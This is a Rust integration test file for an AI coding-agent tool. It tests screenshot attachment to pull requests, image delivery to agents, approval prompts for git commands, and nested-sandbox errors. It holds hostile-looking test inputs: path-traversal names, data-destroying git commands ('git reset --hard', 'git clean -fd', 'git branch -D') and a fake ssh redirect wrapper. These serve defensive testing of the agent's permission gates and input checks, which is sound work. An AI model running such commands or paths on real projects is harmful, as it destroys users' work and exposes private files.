fn took_pictures(t: &T, id: &str, captions: &[&str]) -> Vec<String> {
    let folder = t.engine.paths.shots(id);
    std::fs::create_dir_all(&folder).unwrap();
    captions.iter().enumerate().map(|(n, c)| {
        let name = format!("look{n}");
        std::fs::write(folder.join(format!("{name}.txt")), PIXEL).unwrap();
        let m = Message { id: name.clone(), role: "tool".into(), tool: Some("look".into()), text: c.to_string(), ok: Some(true), ..Default::default() };
        t.engine.update(id, |r| r.messages.push(m));
        name
    }).collect()
}

#[tokio::test(flavor = "multi_thread")]
async fn a_pull_request_shows_only_the_pictures_that_were_chosen() {
    let Some(t) = setup("proof") else { return };
    sh(&t.repo, "git clone -q --bare . ../remote.git");
    let base = t.repo.parent().unwrap().display().to_string().replace('\\', "/");
    std::fs::write(t.repo.join("../ssh.sh"), format!("for a in \"$@\"; do last=$a; done\nexec git \"$(echo \"$last\" | cut -d' ' -f1 | sed s/^git-//)\" '{base}/remote.git'\n")).unwrap();
    sh(&t.repo, &format!("git remote add origin git@github.com:acme/app.git && git config core.sshCommand \"sh '{base}/ssh.sh'\""));
    std::fs::create_dir_all(t.repo.join("../gh.d")).unwrap();
    let bare = |cmd: &str| sh(&t.repo, &format!("git --git-dir ../remote.git {cmd}"));
    let open = async |pictures: &dyn Fn(Vec<String>) -> Vec<String>| {
        let id = t.start("COMMIT it", "code").await;
        t.done(&id).await;
        let tree = t.engine.changes(&id, false).await.unwrap().tree;
        let pictures = pictures(took_pictures(&t, &id, &["Before", "After"]));
        let (_, warning) = t.engine.publish(PublishRequest { run_id: id.clone(), tree: tree.clone(), title: "Add it".into(), body: "Why".into(), pictures, ..Default::default() }).await.unwrap();
        (t.engine.get_run(&id).unwrap(), tree, warning)
    };
    let kept = || bare("for-each-ref --format='%(objectname)' refs/tota");

    // None is sent unless it was chosen.
    let (_, _, warning) = open(&|_| vec![]).await;
    assert_eq!((warning, kept().as_str()), (None, ""));

    let (r, tree, warning) = open(&|p| p[1..].to_vec()).await;
    assert_eq!(warning, None);
    let sha = kept();
    assert_eq!(bare(&format!("ls-tree --name-only {sha}")), "1.png");
    assert_eq!(bare(&format!("cat-file -s {sha}:1.png")), "70", "the picture as it was");
    assert_eq!(bare(&format!("rev-list --count {sha}")), "1", "nothing of the project is in it");
    // Not in the code, nor in what the commit says.
    let branch = r.branch.unwrap();
    assert_eq!(bare(&format!("rev-parse '{branch}^{{tree}}'")), tree);
    assert_eq!(bare(&format!("log -1 --format=%B {branch}")).trim(), "Add it\n\nWhy");
    #[cfg(unix)]
    assert!(std::fs::read_to_string(t.repo.join("../gh.log")).unwrap().contains(&format!("body=Why\n\n**What it looks like**\n\n_After_\n\n![After](https://github.com/acme/app/blob/{sha}/1.png?raw=true)")));

    // Nothing goes online for a pull request that could not be opened, or can't show it.
    #[cfg(unix)]
    for (fails, opened, seen) in [("pr-create.fail", false, ""), ("api---hostname.fail", true, r#"{"body":"Why"}"#), ("api---hostname.fail", true, "{}")] {
        std::fs::write(t.repo.join("../gh.d/pr-view"), seen).unwrap();
        let file = t.repo.join("../gh.d").join(fails);
        std::fs::write(&file, "GitHub is down").unwrap();
        let id = t.start("COMMIT it", "code").await;
        t.done(&id).await;
        let tree = t.engine.changes(&id, false).await.unwrap().tree;
        let pictures = took_pictures(&t, &id, &["Before"]);
        let done = t.engine.publish(PublishRequest { run_id: id.clone(), tree, title: "Add it".into(), pictures, ..Default::default() }).await;
        assert_eq!(done.is_ok(), opened, "{done:?}");
        assert!(done.map_or_else(|e| e, |(_, w)| w.unwrap()).contains("GitHub is down"));
        // The answer of a change that was made can get lost. While nobody can tell, they stay.
        assert_eq!(kept().lines().count(), if seen == "{}" { 2 } else { 1 }, "{seen}");
        assert!(kept().contains(&sha), "the ones from before");
        std::fs::remove_file(file).unwrap();
        std::fs::remove_file(t.repo.join("../gh.d/pr-view")).unwrap();
    }

    // One that is gone is no reason to lose the pull request.
    let (r, _, warning) = open(&|_| vec!["../../config".into()]).await;
    assert!(warning.unwrap().contains("without the pictures") && r.pr.is_some());
}

#[tokio::test(flavor = "multi_thread")]
async fn pictures_go_with_the_message_to_either_agent() {
    let Some(t) = setup("pictures") else { return };
    let said = |r: &Run| r.messages.iter().rev().find(|m| m.role == "assistant").unwrap().text.clone();
    let sent = |r: &Run| r.messages.iter().rev().find(|m| m.role == "user").unwrap().pictures.clone();
    let two = vec![PIXEL.to_string(); 2];
    for agent in ["", "claude-code"] {
        let mut c = t.engine.config();
        c.agent = agent.into();
        t.engine.save_config(c).unwrap();
        let id = t.start_with("SEE this", "ask", |r| (r.pictures, r.model) = (two.clone(), agent.is_empty().then(|| "mock/eyes".into()))).await;
        let r = t.done(&id).await;
        assert_eq!(said(&r), "sees 2 of 2", "{agent}: {r:#?}");
        // Kept beside the task, not in it, and only given out by the name it was sent under.
        assert!(!serde_json::to_string(&r).unwrap().contains("iVBOR"));
        assert_eq!(t.engine.picture(&id, &sent(&r)[1]).unwrap(), PIXEL);
        assert!(t.engine.picture(&id, "../../state.json").is_err());
        // A later one goes along once, and the earlier ones are still in the conversation.
        t.engine.send_with(&id, "SEE more", &two[..1]).unwrap();
        let r = t.done(&id).await;
        assert_eq!(said(&r), "sees 1 of 3", "{agent}: {r:#?}");
        assert!(r.unsent_pictures.is_empty());
        t.engine.send(&id, "SEE nothing new").unwrap();
        assert_eq!(said(&t.done(&id).await), "sees 0 of 3");
        // Without its session it gets everything again.
        std::fs::remove_file(r.session_file.as_ref().unwrap()).unwrap();
        t.engine.send(&id, "SEE").unwrap();
        assert_eq!(said(&t.done(&id).await), "sees 3 of 3");
        t.engine.delete(&id).await.unwrap();
        assert!(!t.engine.paths.shots(&id).exists());
    }

    // One sent while the task works reaches it too.
    let id = t.start_with("LOOP_ASK", "ask", |r| r.model = Some("mock/eyes".into())).await;
    t.until(&id, "the question", |r| !r.gates.is_empty()).await;
    t.engine.send_with(&id, "SEE it now", &two).unwrap();
    let g = t.engine.get_run(&id).unwrap().gates[0].id.clone();
    t.engine.answer(&id, &g, json!({ "answer": "yes" })).unwrap();
    assert_eq!(said(&t.done(&id).await), "sees 2 of 2");

    // What no model can read is refused before anything is said.
    let before = t.engine.get_run(&id).unwrap().messages.len();
    let files = || std::fs::read_dir(t.engine.paths.shots(&id)).unwrap().count();
    let kept = files();
    for bad in ["data:image/svg+xml;base64,PHN2Zz4=", "data:image/png;base64,", "data:image/png;base64,a b", "https://example.com/x.png"] {
        assert!(t.engine.send_with(&id, "SEE", &[PIXEL.into(), bad.into()]).is_err(), "{bad}");
    }
    assert!(t.engine.send_with(&id, "SEE", &vec![PIXEL.to_string(); 9]).unwrap_err().contains("at most 8"));
    // One that can't be saved takes those before it along.
    if cfg!(unix) {
        let shots = t.engine.paths.shots(&id);
        sh(&shots, "chmod 500 .");
        assert!(t.engine.send_with(&id, "SEE", &two).is_err());
        sh(&shots, "chmod 700 .");
    }
    // Nor is one left behind when the message itself can't go.
    t.engine.set_paused(true);
    assert!(t.engine.send_with(&id, "SEE", &two).unwrap_err().contains("paused"));
    t.engine.set_paused(false);
    assert_eq!((t.engine.get_run(&id).unwrap().messages.len(), files()), (before, kept));

    // A model that can't see still gets the words, and Tota knows which ones those are.
    let pi = tota_lib::pi_config::get_pi_config().await;
    assert_eq!((pi.blind, pi.usual.as_deref()), (vec!["mock/m".to_string()], Some("mock/m")));
    let id = t.start_with("SEE this", "ask", |r| (r.pictures, r.model) = (two.clone(), Some("mock/m".into()))).await;
    let r = t.done(&id).await;
    assert!(r.status == Status::Done && said(&r) == "sees 0 of 0", "{r:#?}");
}

/// Someone who said not to ask is not asked about git that stays in the task's copy. The copy shares its branches with the project, so about those Tota still asks.
#[tokio::test(flavor = "multi_thread")]
async fn git_asks_only_about_what_leaves_the_copy() {
    let Some(t) = setup("git-held") else { return };
    let bash = |c: &str| ("bash", json!({ "command": c }));
    sh(&t.repo, "git branch keep");
    let own = [
        // Only a text that has it in it.
        bash("cat > setup.sh <<'EOF'\ngit remote add origin https://example.com/x.git\nEOF"),
        bash("git remote add mine https://example.com/x.git; git config user.name Other; git config --global user.nick Other; echo tried"),
        bash("echo more > README.md; git reset --hard; git clean -fd"),
    ];
    for ask in ["git branch -D keep", "git branch -qD keep", "git branch --delete --force keep", "git branch -f keep HEAD", "git branch -M keep gone"] {
        let steps: Vec<_> = own.iter().cloned().chain([bash(ask)]).collect();
        let id = t.start_with(&proposals::tools(&steps), "code", |r| r.no_ask = true).await;
        let r = t.until(&id, "a question", |r| !r.gates.is_empty()).await;
        if !boxed() {
            // Nothing holds any of it there, so the first one asks.
            assert_ne!(r.gates[0].payload["command"], json!(ask));
            t.engine.stop(&id);
            return;
        }
        assert_eq!(r.gates[0].payload["command"], json!(ask), "{r:#?}");
        t.engine.answer(&id, &r.gates[0].id, json!({ "approved": false })).unwrap();
        t.done(&id).await;
        assert_eq!(sh(&t.repo, "git branch --list keep").trim(), "keep");
        assert!(!sh(&t.repo, "cat .git/config").contains("[remote"));
        assert_eq!(sh(&t.repo, "git config user.name; git config user.nick || true"), "t");
    }
}

/// Tools such as Swift start a sandbox of their own, which can't work in ours. The bare error says nothing of that.
#[tokio::test(flavor = "multi_thread")]
async fn a_sandbox_in_the_sandbox_is_explained() {
    if !boxed() {
        return;
    }
    let Some(t) = setup("nested") else { return };
    let bash = |c: &str| ("bash", json!({ "command": c }));
    let own = "/usr/bin/sandbox-exec -p '(version 1)(allow default)(deny file-write* (subpath \"/usr\"))' /usr/bin/true";
    let id = t.start(&proposals::tools(&[bash(own), bash("echo other; exit 3")]), "code").await;
    let r = t.done(&id).await;
    let said: Vec<_> = tool(&r, "bash").iter().map(|m| m.output.clone().unwrap()).collect();
    assert!(said[0].contains("--disable-sandbox") && said[0].contains("code 71") && !said[1].contains("sandbox"), "{said:#?}");
}
